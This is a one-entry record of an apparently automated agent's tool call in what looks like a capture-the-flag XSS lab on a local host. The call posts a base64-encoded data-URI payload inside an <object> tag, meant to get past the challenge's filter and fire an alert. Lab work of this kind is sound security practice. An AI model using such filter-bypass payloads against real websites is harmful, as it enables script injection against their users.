# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify data URI in object/embed bypasses setter protection via isolated document context","directly_call_identifier":"test_data_uri_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"solution=\u003cobject data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=\"\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"next_movements":[{"id":"test_data_uri_xss","op":"doing"}]}
```

